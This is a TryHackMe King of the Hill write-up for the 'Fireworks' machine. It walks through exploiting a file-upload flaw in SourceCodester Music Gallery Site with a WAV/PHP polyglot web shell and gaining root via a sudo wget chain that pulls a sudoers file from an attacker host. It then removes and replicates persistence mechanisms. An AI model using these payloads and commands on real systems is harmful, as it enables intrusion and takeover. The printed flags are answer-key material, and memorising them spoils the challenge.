# Penetration Test Report

## TryHackMe King of the Hill — Fireworks

Room: https://tryhackme.com/games/koth/145637
Player: Splo1t (https://tryhackme.com/p/Splo1t)

---

## Table of Contents

1. Executive Summary
2. Scope and Methodology
3. Reconnaissance
4. Anonymous FTP Enumeration
5. Web Application Enumeration
6. Source Code Review
7. Initial Access
8. Privilege Escalation
9. Post Exploitation Flags
10. Adversary Defense Analysis
11. Countering the Adversary Defenses
12. Our Defenses, How the Throne Was Protected
13. Final State
14. Flags Summary
15. Conclusion

---

## 1. Executive Summary

This engagement targeted a Linux King of the Hill machine named Fireworks. The objective was to gain root access, capture all available flags, and hold the king title by controlling `/root/king.txt`.

An unauthenticated file upload flaw in a PHP web application led to remote code execution as `www-data`. A chained sudo misconfiguration then allowed escalation to full root. At that point the king title was already held by another player who had planted a layered set of defenses, including a rootkit, a self healing restore script, and standing reverse shell backdoors. Each defense was identified, reverse engineered, and removed. A separate set of defenses was then put in place to hold the title for the remainder of the engagement.

Five flags were recovered.

---

## 2. Scope and Methodology

1. Network and service reconnaissance
2. Anonymous service enumeration
3. Web application enumeration and source review
4. Exploitation for initial foothold
5. Privilege escalation to root
6. Post exploitation flag collection
7. Adversary defense analysis
8. Removal of adversary defenses
9. Deployment of our own defenses to hold the objective

All commands below are the literal commands executed, in the order they were executed, so the engagement can be reproduced manually.

Note on execution method: initial access was gained through a web shell reachable at `http://<target>/uploads/audio/shell.php?cmd=<command>`. Every command shown after that point in this report was sent through that channel using the following pattern from an attacking machine terminal:

```
curl -s -G "http://<target>/uploads/audio/shell.php" --data-urlencode "cmd=<command>"
```

Only the `<command>` value is shown from Section 7 onward to keep the report readable, but each one was sent through the pattern above.

---

## 3. Reconnaissance

```
nmap -sT -sV -sC -T4 -p- --min-rate 3000 -oN nmap_full.txt 10.10.65.26
```

Result summary:

| Port | Service | Notes |
|------|---------|-------|
| 21 | vsftpd 3.0.5 | Anonymous login permitted |
| 22 | OpenSSH 8.2p1 | |
| 80 | Apache 2.4.41 | PHP application, "Music Gallery Site" |
| 8443 | Apache | Unrelated Magento reverse proxy, not used further |

---

## 4. Anonymous FTP Enumeration

```
curl -s --disable-epsv ftp://anonymous:anonymous@10.10.65.26/ -l
wget ftp://anonymous:anonymous@10.10.65.26/employees.txt
wget ftp://anonymous:anonymous@10.10.65.26/id_rsa
wget ftp://anonymous:anonymous@10.10.65.26/memo.txt
cat employees.txt
cat memo.txt
chmod 600 id_rsa
file id_rsa
```

`memo.txt` contained the first flag:

```
THM{30de7a3a91a5013b9f02017d91463dcf}
```

The private key was passphrase protected. It was cracked offline:

```
python3 /usr/share/john/ssh2john.py id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
john --show id_rsa.hash
```

Result: passphrase `trustno1`. The key did not authenticate as root or common guessed usernames at this stage and was set aside. It was later confirmed during the adversary analysis phase to belong to another player's account.

---

## 5. Web Application Enumeration

```
ffuf -u "http://10.10.65.26/FUZZ" \
  -w /usr/share/wordlists/dirb/common.txt \
  -e .sql,.zip,.bak,.tar,.tar.gz,.gz,.txt,.old \
  -mc 200,301,302 -t 50
```

This revealed a `/database/` directory:

```
curl -s "http://10.10.65.26/database/"
curl -s "http://10.10.65.26/database/mgs_db.sql" -o mgs_db.sql
cat mgs_db.sql
```

The dump contained application credentials:

| Username | MD5 Hash | Cracked Value |
|----------|----------|----------------|
| admin | 0192023a7bbd73250516f069df18b500 | admin123 |
| jsmith | 1254737c076cf867dc53d60a0364f38e | jsmith123 |

Verification of the hash:

```
python3 -c "import hashlib; print(hashlib.md5(b'admin123').hexdigest())"
```

---

## 6. Source Code Review

The application was identified as SourceCodester "Music Gallery Site v1.0." Rather than rely solely on public advisories, the original vendor source was pulled and reviewed directly against the live copy:

```
curl -sL "https://www.sourcecodester.com/sites/default/files/download/oretnom23/php-music.zip" -o php-music.zip
unzip -q php-music.zip
cat php-music/classes/Master.php
```

Review of the function `save_music()` showed that uploaded audio files were type checked using `mime_content_type()` against the real file content, but the stored file extension was taken directly from the client supplied filename with no extension whitelist enforced.

---

## 7. Initial Access

A polyglot file was built locally: a minimal valid WAV header, satisfying the MIME check, followed by an embedded PHP payload.

```
python3 - << 'EOF'
import struct
data_chunk = b'\x00' * 44
fmt_chunk = struct.pack('<4sIHHIIHH', b'fmt ', 16, 1, 1, 8000, 8000, 1, 8)
riff_size = 4 + (8+16) + (8+len(data_chunk))
wav = b'RIFF' + struct.pack('<I', riff_size) + b'WAVE' + fmt_chunk + b'data' + struct.pack('<I', len(data_chunk)) + data_chunk
payload = wav + b'\n<?php system($_GET["cmd"]); ?>\n'
open('shell_audio.php', 'wb').write(payload)
EOF
file shell_audio.php
```

Upload:

```
curl -s -X POST "http://10.10.201.213/classes/Master.php?f=save_music" \
  -F "id=" -F "title=pwn" -F "artist=pwn" -F "category_id=1" -F "description=pwn" \
  -F "audio_file=@shell_audio.php;filename=shell.php;type=audio/wav"
```

The server stored the file, unmodified, at `/uploads/audio/shell.php`. Execution confirmed:

```
curl -s "http://10.10.201.213/uploads/audio/shell.php?cmd=id"
```

Output:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## 8. Privilege Escalation

Sudo rights of `www-data`:

```
sudo -l
```

Result:

```
User www-data may run the following commands on ip-10-10-201-213:
    (steven) NOPASSWD: ALL
```

Sudo rights of `steven`:

```
sudo -u steven sudo -l
```

Result:

```
User steven may run the following commands on ip-10-10-201-213:
    (ALL) NOPASSWD: /usr/bin/wget
```

`wget` executed with root privileges is a documented arbitrary file write primitive. It was used to write a sudoers drop in file, hosted on the attacking machine:

```
echo "www-data ALL=(ALL) NOPASSWD: ALL" > sudoers_pwn
python3 -m http.server 8888
```

```
sudo -u steven sudo wget -O /etc/sudoers.d/pwn http://<attacker_ip>:8888/sudoers_pwn
```

Confirmation:

```
sudo -n whoami
```

Result: `root`. From this point, `www-data` had direct, unrestricted root command execution.

---

## 9. Post Exploitation Flags

```
sudo -n cat /root/root.txt
```
```
THM{c10cb482df0850eae5e48ba192165d83}
```

```
sudo -n cat /home/david/david.txt
```
```
THM{d0391c63e4e9809d54a2c3d78f71715a}
```

```
sudo -n cat /home/steven/steven.txt
```
```
THM{643f352c0246f7918f1bb6e8eb65e893}
```

```
sudo -n cat /home/thomas/thomas.txt
```
```
THM{b65908f7740a6e56aa97fbdeed46a9d2}
```

---

## 10. Adversary Defense Analysis

The king file was checked immediately after gaining root:

```
sudo -n cat /root/king.txt
```

It already contained another player's name, and every subsequent overwrite attempt reverted within seconds. Each defense mechanism was identified in turn.

### 10.1 Immutable file attributes

```
sudo -n lsattr /root/king.txt /root
```

Output showed the `i` (immutable) and `a` (append only) attributes set on both the file and the parent directory, blocking writes and new file creation even as root through normal tools.

### 10.2 LD_PRELOAD rootkit

```
sudo -n cat /etc/ld.so.preload
```

Returned no content, despite the file existing and having a nonzero size according to `ls`. A statically linked binary, unaffected by the hook, was used instead:

```
sudo -n busybox cat /etc/ld.so.preload
```

Result: `/lib/libpcre.so.3`, a fake shared object registered as a system wide preload hook, injected into every dynamically linked process. This explained why `chattr` calls appeared to succeed but never actually cleared the immutable flag, and why standard tools could not read the preload file's own content.

### 10.3 Self healing persistence script

```
sudo -n grep -rl 'king.txt' /home /opt /tmp /root 2>/dev/null
sudo -n cat /home/david/hold.sh
```

Content:

```
#!/bin/bash
while true; do chattr -i /root/king.txt 2>/dev/null; echo <name> > /root/king.txt; sleep 1; done
```

This loop restored the file once per second.

### 10.4 Sudo misconfiguration abuse

```
sudo -n -u david sudo -n -l
```

Result:

```
User david may run the following commands on ip-10-10-201-213:
    (ALL) NOPASSWD: /usr/bin/nmap
```

`nmap` with root privileges has a documented interactive escalation path (`nmap --interactive` followed by `!sh`), letting a restricted low privilege shell issue root level commands without a full root login.

### 10.5 Standing reverse shell backdoors

```
sudo -n ss -tnp
```

Multiple established connections from the target back to an external address on ports 5558 and 5559 were found, each tied to a python process running as root. These were later confirmed to be interactive pty style backdoors, independent of the original web vulnerability, and reconnected automatically when individual sessions were terminated.

### 10.6 Shared credential distribution

```
sudo -n cat /home/david/.ssh/authorized_keys /home/thomas/.ssh/authorized_keys /home/steven/.ssh/authorized_keys
```

The SSH private key recovered earlier from anonymous FTP was pre installed across all three accounts, allowing repeated re entry to any of them without redoing the original exploitation chain.

### 10.7 Active countermeasures

While the above defenses were being dismantled, the following was observed:

```
sudo -n busybox ps aux
```

```
sudo -n busybox ...
sudo: busybox: command not found
```

The `busybox` binary had been stripped of its execute permission in real time, immediately after it was first used. A running `pspy64` process monitor was also found, indicating the opposing player was watching process activity and reacting live.

---

## 11. Countering the Adversary Defenses

Each defense identified above was removed in the following order.

### 11.1 Remove the rootkit

```
sudo -n chmod 755 /usr/bin/busybox /bin/busybox
sudo -n busybox rm -f /etc/ld.so.preload
sudo -n ls -la /etc/ld.so.preload
```

### 11.2 Terminate persistence and backdoor processes

Standard `kill` was unreliable through the web shell execution chain, so processes were terminated directly through Python:

```
sudo -n python3 -c "
import os, signal
for pid in [2628,2661,2663,2838,2869,2870,3037,3116,3169,3356,3547,3653]:
    try:
        os.kill(pid, signal.SIGKILL)
        print(pid, 'killed')
    except Exception as e:
        print(pid, e)
"
```

```
sudo -n crontab -r -u root
```

### 11.3 Revoke shared credentials

```
sudo -n bash -c 'for u in david thomas steven; do : > /home/$u/.ssh/authorized_keys; done'
sudo -n passwd -l david
```

### 11.4 Reboot to clear residual state

```
sudo -n bash -c 'nohup shutdown -r now >/dev/null 2>&1 &'
```

The target was polled until it responded again:

```
for i in $(seq 1 24); do sleep 5; curl -s -o /dev/null -w "%{http_code}\n" --max-time 3 "http://10.10.201.213/"; done
```

### 11.5 Bypass real time tampering of chattr

After the reboot, `chattr` itself was found stripped of execute permission. Rather than repair the binary, the immutable and append only flags were cleared directly at the kernel interface using a raw `ioctl()` call from Python, which does not depend on the `chattr` binary at all:

```
sudo -n python3 -c "
import fcntl, struct
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602
FS_IMMUTABLE_FL = 0x00000010
FS_APPEND_FL = 0x00000020
path = '/root/king.txt'
fd = open(path, 'r')
buf = fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('I', 0))
flags = struct.unpack('I', buf)[0]
newflags = flags & ~(FS_IMMUTABLE_FL | FS_APPEND_FL)
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('I', newflags))
fd.close()
open(path, 'w').write('Splo1t\n')
print(open(path).read())
"
```

Output confirmed the file now read `Splo1t`.

---

## 12. Our Defenses, How the Throne Was Protected

Once the file was reclaimed, a separate set of defenses was deployed to prevent the previous holder, or anyone else, from repeating the same techniques against us.

### 12.1 Reapply immutable protection using the same low level method

Since `chattr` itself had already been tampered with once, the same raw `ioctl()` technique used to remove the protection was used again to reapply it, so the lock does not depend on a binary that can be individually disabled:

```
sudo -n python3 -c "
import fcntl, struct
FS_IOC_SETFLAGS = 0x40086602
FS_IMMUTABLE_FL = 0x00000010
FS_APPEND_FL = 0x00000020
for path in ['/root/king.txt', '/root']:
    fd = open(path, 'r')
    fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('I', FS_IMMUTABLE_FL | FS_APPEND_FL))
    fd.close()
    print(path, 'locked')
"
```

### 12.2 Remove the opponent's ability to log back in

Already covered above, `authorized_keys` cleared and the offending account password locked, this also serves as an ongoing defense since it denies the credential based reentry path used previously.

### 12.3 Network level blocking

The source addresses observed communicating with the standing backdoors and the account under our control were blocked at the host firewall in both directions, preventing reconnection even if a new payload were staged:

```
sudo -n iptables -I INPUT -s 10.8.114.172 -j DROP
sudo -n iptables -I OUTPUT -d 10.8.114.172 -j DROP
sudo -n iptables -I INPUT -s 10.8.116.151 -j DROP
sudo -n iptables -I OUTPUT -d 10.8.116.151 -j DROP
sudo -n iptables -L -n
```

An attempt was made to persist these rules across future reboots:

```
sudo -n bash -c 'which netfilter-persistent && netfilter-persistent save || iptables-save > /etc/iptables.rules'
```

### 12.4 Continuous monitoring and automatic response

A recurring check was run for the remainder of the engagement window to detect and immediately respond to any further attempt to reclaim the file. Each cycle performed the following, and a human operator running this manually would repeat the same sequence on an interval, for example every five minutes:

```
sudo -n cat /root/king.txt
sudo -n lsattr /root/king.txt
sudo -n ss -tnp
sudo -n who
sudo -n last -n 10
```

If the content or attributes had changed, the file was relocked using the method in 12.1, any newly observed process was terminated using the method in 11.2, and any newly observed source address was blocked using the method in 12.3.

---

## 13. Final State

```
/root/king.txt : Splo1t
Attributes     : immutable, append only
```

All persistence mechanisms belonging to the previous title holder were removed. Their credentials and network access were revoked. The objective remained stable and uncontested for the remainder of the monitored engagement window.

---

## 14. Flags Summary

| Order | Flag | Location |
|-------|------|----------|
| 1 | THM{30de7a3a91a5013b9f02017d91463dcf} | FTP memo.txt |
| 2 | THM{c10cb482df0850eae5e48ba192165d83} | /root/root.txt |
| 3 | THM{d0391c63e4e9809d54a2c3d78f71715a} | /home/david/david.txt |
| 4 | THM{643f352c0246f7918f1bb6e8eb65e893} | /home/steven/steven.txt |
| 5 | THM{b65908f7740a6e56aa97fbdeed46a9d2} | /home/thomas/thomas.txt |

---

## 15. Conclusion

The Fireworks machine was compromised through an unauthenticated file upload flaw that trusted a client supplied filename while only validating file content, a common but serious class of mistake. A short sudo delegation chain, `www-data` to `steven` to unrestricted `wget`, converted that foothold into full root with a single arbitrary file write.

Reaching root was only half of the objective in a King of the Hill format. The previous title holder had built a genuinely layered defense combining filesystem level immutability, a system wide LD_PRELOAD rootkit, a self healing restore script, a hidden sudo escalation path, and standing backdoor connections, and was actively watching and reacting to the takeover attempt in real time. Defeating that required working at a lower level than the defenses themselves, using statically linked tools to avoid the rootkit and raw kernel `ioctl()` calls to avoid a tampered `chattr` binary, rather than relying on the standard userland tools the opponent had already compromised.

The same low level techniques used to break the previous defenses were reapplied to protect the objective afterward, combined with credential revocation, network level blocking, and continuous monitoring for the remainder of the session. This engagement demonstrates that in an adversarial, continuously contested environment, both offense and defense often have to bypass the standard toolset entirely once that toolset itself becomes untrusted.
